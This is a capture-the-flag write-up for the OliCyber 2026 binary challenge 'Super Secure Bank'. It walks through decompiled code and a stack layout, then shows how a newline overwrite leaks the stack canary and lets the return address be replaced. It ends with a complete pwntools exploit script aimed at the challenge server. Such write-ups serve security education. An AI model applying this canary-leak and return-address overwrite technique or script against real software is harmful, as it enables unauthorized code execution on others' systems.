# Super Secure Bank

| | |
|---|---|
| **Section** | OliCyber 2026 Selezione Territoriale |
| **Category** | binary |
| **Solves** | 43 |

## Overview

`Super Secure Bank` is a menu-driven binary with three options: deposit, get rich and exit. The second option only prints "Sorry this function is not available yet", but the function behind it, `get_rich`, opens the file `flag` and prints its contents. The goal is to redirect execution there.

The binary has no PIE, NX is enabled and the stack is protected by a canary.

## Solve

The menu loop itself is not interesting. The relevant function is `deposit`:

```c
unsigned __int64 deposit()
{
  int buf; // [rsp+10h] [rbp-18h] BYREF
  _BYTE v2[4]; // [rsp+14h] [rbp-14h] BYREF
  unsigned __int64 v3; // [rsp+18h] [rbp-10h]

  v3 = __readfsqword(0x28u);
  v2[0] = 0;
  buf = 0;
  printf(format: "Insert your bank name length (max %lu): ", 15);
  __isoc99_scanf(a1: "%hhu%*c", a2: v2);
  if ( v2[0] > 0xEu )
  {
    puts(s: "Bank Name too long!");
  }
  else
  {
    puts(s: "Ok..... bank name length valid");
    printf(format: "Insert your credit card pin: ");
    read_digits(fd: 0, &buf);
    printf(format: "Ok..... credit card pin is: %s\n", (const char *)&buf);
    printf(format: "Insert your bank name: ");
    read_exactly(fd: 0);
    puts(s: "Ok..... bank name valid");
    puts(s: "Depositing some money to the provided credit card, please wait....");
  }
  return v3 - __readfsqword(0x28u);
}
```

The decompiler drops two arguments of `read_exactly`, but the assembly passes `rsp` (the bank name buffer) and `v2[0]` (the length).

The PIN reader has no upper bound:

```c
unsigned __int64 __fastcall read_digits(int fd, char *buf)
{
  char v4; // bl
  unsigned __int64 v6; // [rsp+8h] [rbp-20h]

  v6 = __readfsqword(0x28u);
  while ( 1 )
  {
    if ( read(fd, buf, nbytes: 1u) != 1 )
      _exit(status: 1);
    v4 = *buf;
    if ( *buf == 10 )
      break;
    ++buf;
    if ( ((*__ctype_b_loc())[v4] & 0x800) == 0 )
    {
      puts(s: "Invalid non digit char found.. exiting");
      _exit(status: 1);
    }
  }
  return v6 - __readfsqword(0x28u);
}
```

Two details make the exploit possible:

1. `read_digits` writes the terminating newline into the buffer before breaking.
2. `v2[0]` is used as the bank name length and is loaded **after** `read_digits` returns.

The stack frame is:

```text
rsp+0x00   bank name buffer
rsp+0x10   pin buffer
rsp+0x14   v2[0] = bank name length
rsp+0x18   canary
rsp+0x20   saved rbx
rsp+0x28   return address
```

The PIN starts at `rsp+0x10` and `v2[0]` is at `rsp+0x14`, so the 5th PIN byte becomes the new bank name length. The initial check `v2[0] > 0xE` happens before the PIN is read, so a valid initial length passes the check and the overwritten value is used later.

Sending 8 digits fills the PIN buffer, `v2` and the padding up to `rsp+0x17`. The newline is then written at `rsp+0x18`, overwriting the least significant byte of the canary. The canary normally starts with `0x00`, so replacing it with `0x0a` makes the following `printf("%s", &buf)` continue past the PIN and leak the upper 7 bytes of the canary.

The 5th digit also sets the bank name length. The digit `'0'` is `0x30`, which is 48, exactly the size of the payload needed later.

The bank name payload is:

```text
24 bytes filler      rsp+0x00 -> rsp+0x17
8 bytes canary       rsp+0x18 -> rsp+0x1f
8 bytes saved rbx    rsp+0x20 -> rsp+0x27
8 bytes get_rich     rsp+0x28 -> rsp+0x2f
```

The return address is replaced directly with `get_rich`; no ROP chain or alignment gadget is needed here.

The exploit script is:

```python
from pwn import *

elf = ELF('./supersecurebank')
get_rich = elf.symbols['get_rich']

p = remote('super-secure-bank.challs.olicyber.it', 38080)

p.sendlineafter(b'Choice: ', b'1')
p.sendlineafter(b'(max 15): ', b'1')
p.sendafter(b'Insert your credit card pin: ', b'00000000\n')

data = p.recvuntil(b'Insert your bank name: ')
prefix = b'Ok..... credit card pin is: '
prompt = b'Insert your bank name: '

body = data[len(prefix):]
body = body[:-len(prompt)]
leaked = body[:-1]
canary = b'\x00' + leaked[9:16]

payload = b'A' * 24
payload += canary
payload += b'B' * 8
payload += p64(get_rich)

p.send(payload)
print(p.recvall(timeout=5).decode(errors='replace'))
```

Running it prints the flag. If the canary leak stops early because one of its bytes is `0x00`, rerun the script.